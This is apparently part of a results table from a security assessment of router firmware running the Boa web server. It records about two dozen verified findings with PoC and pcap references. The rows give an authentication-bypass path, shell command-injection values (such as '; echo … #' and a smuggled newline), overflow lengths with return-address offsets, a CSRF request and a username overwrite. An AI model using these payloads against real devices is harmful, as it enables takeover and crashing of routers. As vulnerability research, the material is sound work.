| VULN-v12-misc-factory | PASS | 84 | evidence/VULN-v12-misc-factory.pcap | poc/vuln-v12-misc-factory.py | REPORT-VULN-v12-misc-factory.md | unauth GET /xinto_factory -> 302 login; unauth GET /into_factory -> 'into_factory success'; unauth GET /exit_factory -> 'exit_factory success'; unauth GET /goform/ate -> 'load mfg success.' ATE page; /easySet.html stays 302 (never logged in) token=RV-c0497fe5c803ac83307e7f70 |
| VULN-v12-bof-forml2tp | PASS | 103 | evidence/VULN-v12-bof-forml2tp.pcap | poc/vuln-v12-bof-forml2tp.py | REPORT-VULN-v12-bof-forml2tp.md | formL2TP strcpy@0x43bf10(fp+0x3a4, boaGetVar 'server') frame=0x580 saved $fp@0x578/$ra@0x57c; control server=7B/467B -> HTTP 200 alive; trigger server=468B -> connection closed, later GET /admin/login.asp connect-failed (Boa dead) |
| VULN-v12-bof-formwlansetup | PASS | 103 | evidence/VULN-v12-bof-formwlansetup.pcap | poc/vuln-v12-bof-formwlansetup.py | REPORT-VULN-v12-bof-formwlansetup.md | formWlanSetup strcpy@0x44c7b4(fp+0x147, boaGetVar 'ssid') frame=0x240 saved $fp@0x238/$ra@0x23c; control ssid=8B/240B -> HTTP 200 alive; trigger ssid=241B -> connection closed, later GET /admin/login.asp connect-failed (Boa dead) |
| VULN-v12-cmdi2-formpingv6 | PASS | 144 | evidence/VULN-v12-cmdi2-formpingv6.pcap | poc/vuln-v12-cmdi2-formpingv6.py | REPORT-VULN-v12-cmdi2-formpingv6.md | unauth POST /boaform/formPingV6 -> 302 login (control, blocked); unauth POST /boaform/adminX/boaform/admin/formPingV6 (auth_authorize prefix-boundary path) with pingV6Addr='::1; echo <token> > web/pv6; #' -> 200 and the handler ran va_cmd('/bin/sh', '-c', 'ping6 -c 4 <input> > /tmp/ping6.tmp 2>&1') -> GET /pv6 200 token=RV-846178c5a36078a5301bd408-3f2570fe; logout restores 302 |
| VULN-v12-cmdi1-formdhcpv6 | PASS | 91 | evidence/VULN-v12-cmdi1-formdhcpv6.pcap | poc/vuln-v12-cmdi1-formdhcpv6.py | REPORT-VULN-v12-cmdi1-formdhcpv6.md | formDhcpv6 strcpy@0x467378(fp+0xa8, boaGetVar 'nameServerIP') frame=0x128 saved $fp@0x120/$ra@0x124; control 2001:db8::1 and 119B -> HTTP 301 alive; trigger 120B -> Boa dies, later GET /admin/login.asp connect-failed |
| VULN-v12-cmdi2-formsetqosbandwidth | PASS | 144 | evidence/VULN-v12-cmdi2-formsetqosbandwidth.pcap | poc/vuln-v12-cmdi2-formsetqosbandwidth.py | REPORT-VULN-v12-cmdi2-formsetqosbandwidth.md | unauth POST /boaform/formSetQosBandwidth -> 302 login (control, blocked); unauth POST /boaform/adminX/boaform/admin/formSetQosBandwidth with enblQos=1 & qosList='d, 1,\necho <mark>>web/qs 11,...' -> 200 errCode 0; qos_ip_range_operate() built system('sh /etc/ip_range.sh <n> add <0x25 slot> ...') where the 0x25 slot string starts with a newline -> line 2 'echo <mark>>web/qs 11 ...' ran -> GET /qs 200 mark=d14be66; logout restores 302 |
| VULN-v12-cmdi1-formdomainblk | PASS | 91 | evidence/VULN-v12-cmdi1-formdomainblk.pcap | poc/vuln-v12-cmdi1-formdomainblk.py | REPORT-VULN-v12-cmdi1-formdomainblk.md | formDOMAINBLK strcpy@0x4c3fe8(fp+0xa8, boaGetVar 'blkDomain') frame=0x128 saved $fp@0x120/$ra@0x124; control example.com and 119B -> HTTP 301 alive; trigger 120B -> Boa dies, later GET /admin/login.asp connect-failed |
| VULN-v12-cmdi1-formipv6route | PASS | 91 | evidence/VULN-v12-cmdi1-formipv6route.pcap | poc/vuln-v12-cmdi1-formipv6route.py | REPORT-VULN-v12-cmdi1-formipv6route.md | formIPv6Route strcpy@0x4b4c60(fp+0xac, boaGetVar 'destNet') frame=0x190 saved $fp@0x188/$ra@0x18c; control ::1 and 219B -> HTTP 301 alive; trigger 220B -> Boa dies, later GET /admin/login.asp connect-failed |
| VULN-v12-cmdi1-formdhcpv6-domainstr | PASS | 91 | evidence/VULN-v12-cmdi1-formdhcpv6-domainstr.pcap | poc/vuln-v12-cmdi1-formdhcpv6-domainstr.py | REPORT-VULN-v12-cmdi1-formdhcpv6-domainstr.md | formDhcpv6 domainStr strcpy@0x46784c(fp+0xa8, boaGetVar 'domainStr') frame=0x128 saved $fp@0x120/$ra@0x124; control example.com and 119B -> HTTP 301 alive; trigger 120B -> Boa dies, later GET /admin/login.asp connect-failed |
| VULN-v12-bof2-formsetlanipv6 | PASS | 103 | evidence/VULN-v12-bof2-formsetlanipv6.pcap | poc/vuln-v12-bof2-formsetlanipv6.py | REPORT-VULN-v12-bof2-formsetlanipv6.md | formSetLanIpv6 strcpy@0x431850(fp+0x144, boaGetVar 'DNS1') frame=0x180 saved $fp@0x178/$ra@0x17c; dhcpMode=1+dnsRange fd00::2..ff+DNSSwitch=1+DNS2= (scaffold fields to reach DNS1 branch); control DNS1=fd00::1/51B -> HTTP 200 alive; trigger DNS1=52B -> connection closed, later GET /admin/login.asp connect-failed (Boa dead) |
| VULN-v12-cmdi1-formipv6route-nexthop | PASS | 89 | evidence/VULN-v12-cmdi1-formipv6route-nexthop.pcap | poc/vuln-v12-cmdi1-formipv6route-nexthop.py | REPORT-VULN-v12-cmdi1-formipv6route-nexthop.md | formIPv6Route strcpy@0x4b4f20(fp+0xd4, boaGetVar 'nextHop') frame=0x190 saved $fp@0x188/$ra@0x18c; control ::1 and 179B -> alive; trigger 180B -> Boa dies, later GET /admin/login.asp connect-failed |
| VULN-v12-sweep2-formpptp-server | PASS | 103 | evidence/VULN-v12-sweep2-formpptp-server.pcap | poc/vuln-v12-sweep2-formpptp-server.py | REPORT-VULN-v12-sweep2-formpptp-server.md | formPPtP boaGetVar('server') -> strcpy@0x43abb0(dst=fp+0x3c8, src=server) no length check; frame=0x558 saved $fp@fp+0x550 (offset 0x188=392) / $ra@0x554; controlA direct path 302 login (blocked); controlB server=391B -> 200 alive; trigger via /boaform/adminX/boaform/admin/formPPtP server=392B -> connection closed, then 3x GET /admin/login.asp connect-failed (Boa dead) |
| VULN-v12-bof3-forml2tp | PASS | 127 | evidence/VULN-v12-bof3-forml2tp.pcap | poc/vuln-v12-bof3-forml2tp.py | REPORT-VULN-v12-bof3-forml2tp.md | formL2TP extra strcpy sinks: username@0x43c194(fp+0x43e) threshold=314, password@0x43c1e4(fp+0x45d) threshold=283, tunnel_secret@0x43c0ac(fp+0x41d) threshold=347 (frame=0x580 saved $fp@0x578); controls username=313/password=282/tunnel_secret=346 -> HTTP 200 alive; trigger username=314 -> connection closed, later GET /admin/login.asp connect-failed (Boa dead) |
| VULN-v12-sweep2-formurl-urlfqdn | PASS | 103 | evidence/VULN-v12-sweep2-formurl-urlfqdn.pcap | poc/vuln-v12-sweep2-formurl-urlfqdn.py | REPORT-VULN-v12-sweep2-formurl-urlfqdn.md | formURL addFQDN non-empty -> boaGetVar('urlFQDN') -> strcpy@0x4c4a54(dst=fp+0xd8, src=urlFQDN) no length check; frame=0x160 saved $fp@fp+0x158 (offset 0x80=128) / $ra@0x15c; controlA direct path 302 login (blocked); controlB urlFQDN=127B -> 200 alive; trigger via /boaform/adminX/boaform/admin/formURL urlFQDN=128B -> connection closed, then 3x GET /admin/login.asp connect-failed (Boa dead) |
| VULN-v12-misc2-substrbypass | PASS | 96 | evidence/VULN-v12-misc2-substrbypass.pcap | poc/vuln-v12-misc2-substrbypass.py | REPORT-VULN-v12-misc2-substrbypass.md | unauth GET /boaform/formGetInfo -> 302 login; unauth GET /boaform/Xcommon/boaform/admin/formGetInfo -> 302 login; unauth GET /boaform/common/boaform/admin/formGetInfo -> 200 JSON lanIp/lanMask; unauth GET /boaform/langX/boaform/admin/formGetInfo -> 200 JSON; unauth GET /boaform/common/boaform/admin/easySetupInfo -> 200 JSON; unauth POST /boaform/common/boaform/admin/formImportOMCIShell -> handler error page (not 302); /easySet.html stays 302 (no login) token=RV-306a0038c6db7f1c8188531e |
| VULN-v12-bof3-formsetvpn | PASS | 127 | evidence/VULN-v12-bof3-formsetvpn.pcap | poc/vuln-v12-bof3-formsetvpn.py | REPORT-VULN-v12-bof3-formsetvpn.md | formSetVPN clientType=l2tp: strcpy@0x43ddfc(fp+0x21a,'userName') threshold=150; also strcpy@0x43dda0(fp+0x180,'server') threshold=304 and strcpy@0x43de58(fp+0x239,'password') threshold=119 (frame=0x2b8 saved $fp@0x2b0); needs an existing chain-0x190 L2TP record (created by a prior formL2TP addL2TP=1 request); control short/149B -> HTTP 200 errCode 0 alive; trigger userName=150B -> connection closed, later GET /admin/login.asp connect-failed (Boa dead) |
| VULN-v12-sweep2-formsetvpn-server | PASS | 151 | evidence/VULN-v12-sweep2-formsetvpn-server.pcap | poc/vuln-v12-sweep2-formsetvpn-server.py | REPORT-VULN-v12-sweep2-formsetvpn-server.md | formSetVPN clientEn=1,clientType=pptp,server non-empty -> strcpy@0x43d974(dst=fp+0xb8, src=server) no length check; frame=0x2b8 saved $fp@fp+0x2b0 (offset 0x1f8=504) / $ra@0x2b4; 0x18f chain record created via unauth formPPtP addPPtP; controlA direct path 302 login; controlB server=503B -> 200 alive; trigger via /boaform/adminX/boaform/admin/formSetVPN server=504B -> connection closed, then 3x GET /admin/login.asp connect-failed (Boa dead) |
| VULN-v12-misc2-csrf | PASS | 120 | evidence/VULN-v12-misc2-csrf.pcap | poc/vuln-v12-misc2-csrf.py | REPORT-VULN-v12-misc2-csrf.md | unauth cross-origin POST formSetDDNS -> 302 login; unauth GET formGetDDNS -> 302 login; admin logged in (IP session) -> 3xx; cross-origin POST (Origin: http://evil.example, Referer: http://evil.example/csrf.html, Sec-Fetch-Site: cross-site) formSetDDNS -> 200 errCode 0; GET formGetDDNS then lists hostname csrf-c432626d9ff1.example.com / csrfuser; entry removed via delacc; after logout the same cross-origin POST -> 302 again; token=RV-581e752b2be1c432626d9ff1 |
| VULN-v12-sweep2-formwanredirect-if | PASS | 115 | evidence/VULN-v12-sweep2-formwanredirect-if.pcap | poc/vuln-v12-sweep2-formwanredirect-if.py | REPORT-VULN-v12-sweep2-formwanredirect-if.md | formWanRedirect boaGetVar('if') -> strcpy@0x4b2f54(dst=global 0x530b48, src=if) no length check; controlA direct path 302 login (blocked); controlB if=724B -> 200 alive; trigger via /boaform/adminX/boaform/admin/formWanRedirect if=725B -> 200 then Boa dead (3x GET /admin/login.asp connect-failed) |
| VULN-v12-sweep1-formdhcpd-dhcpdns | PASS | 65 | evidence/VULN-v12-sweep1-formdhcpd-dhcpdns.pcap | poc/vuln-v12-sweep1-formdhcpd-dhcpdns.py | REPORT-VULN-v12-sweep1-formdhcpd-dhcpdns.md | formDhcpd dhcpdns: boaGetVar@0x473e20 missing field -> returns a2 default empty-string @0x4e0ba8 (.rodata, mapped r--p); in-place sb@0x473e54 -> SIGSEGV (qemu exec trace: block 0x473e30 -> sigsegv@0x41da1c); gate dhcpdenable=2 & dhcpSubnetMask=255.255.255.0; control with dhcpdns=1 -> HTTP 200 alive; trigger without dhcpdns -> POST reset, subsequent GET /admin/login.asp connect-failed |
| VULN-v12-bof4-formsettelnet | PASS | 79 | evidence/VULN-v12-bof4-formsettelnet.pcap | poc/vuln-v12-bof4-formsettelnet.py | REPORT-VULN-v12-bof4-formsettelnet.md | formSetTelnet cJSON error reply: strcpy@0x4c37a8(fp+0xac, 0x40B buffer) of cJSON_Print output (74 chars with errStatus "The configuration parameter is invalid!") overwrites saved $fp@fp+0xf0 (offset 68) and saved $ra@fp+0xf4 (offset 72) -> jr $ra to 0x0a7d0020 (SIGSEGV); control POST /boaform/formSetLanIpv6 DNS1=fd00::1 -> HTTP 200 errCode, Boa alive; trigger POST /boaform/formSetTelnet telnetEn= (empty) -> connection closed, later 3x GET /admin/login.asp connect-failed (Boa dead) |
| VULN-v12-sweep2-formrconfig-pwd | PASS | 156 | evidence/VULN-v12-sweep2-formrconfig-pwd.pcap | poc/vuln-v12-sweep2-formrconfig-pwd.py | REPORT-VULN-v12-sweep2-formrconfig-pwd.md | formRconfig boaGetVar('pwd') -> strcpy@0x49dcec(dst=g_rUserPass 0x530ff4, 31B) no length check after boaAddUser returns 0; pwd offset 32 = g_login_username@0x531014; controlA unauth direct path 302 / page 302; login admin admin; controlB pwd=31B -> login-user still admin; trigger via /boaform/adminX/boaform/admin/formRconfig pwd=32xA+'PWNED' -> login-user == 'PWNED' (state change) while Boa remains alive |

总计 24 条：PASS=24 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
